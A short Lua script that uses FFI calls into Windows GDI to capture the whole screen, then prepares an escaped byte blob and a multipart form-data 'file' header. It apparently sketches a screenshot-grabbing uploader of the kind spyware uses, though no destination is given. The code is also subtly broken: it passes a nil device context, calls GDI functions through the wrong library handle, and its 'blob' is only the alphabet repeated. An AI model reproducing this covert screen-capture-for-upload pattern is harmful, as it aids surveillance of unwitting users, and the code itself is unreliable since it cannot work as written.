local ffi = require("ffi")
local gdi = ffi.load("gdi32")
ffi.cdef[[ int GetSystemMetrics(int); void* CreateDIBSection(void*, void*, unsigned int, void**, void*, unsigned long); int BitBlt(void*, int, int, int, int, void*, int, int, unsigned long); ]]
local w = ffi.C.GetSystemMetrics(0)
local h = ffi.C.GetSystemMetrics(1)
local hdc = nil
local dib = ffi.C.CreateDIBSection(hdc, nil, 0, nil, nil, 0)
ffi.C.BitBlt(hdc, 0, 0, w, h, hdc, 0, 0, 0x00CC0020)
local blob = "\065\066\067\068\069\070\071\072\073\074\075\076\077\078\079\080\081\082\083\084\085\086\087\088\089\090\065\066\067\068\069\070\071\072\073\074\075\076\077\078\079\080\081\082\083\084\085\086\087\088\089\090\065\066\067\068\069\070\071\072\073\074\075\076\077\078\079\080\081\082\083\084\085\086\087\088\089\090\065\066\067\068\069\070\071\072\073\074\075\076\077\078\079\080\081\082\083\084\085\086\087\088\089\090\065\066\067\068\069\070"
local hdr = "Content-Disposition: form-data; name=\"file\""
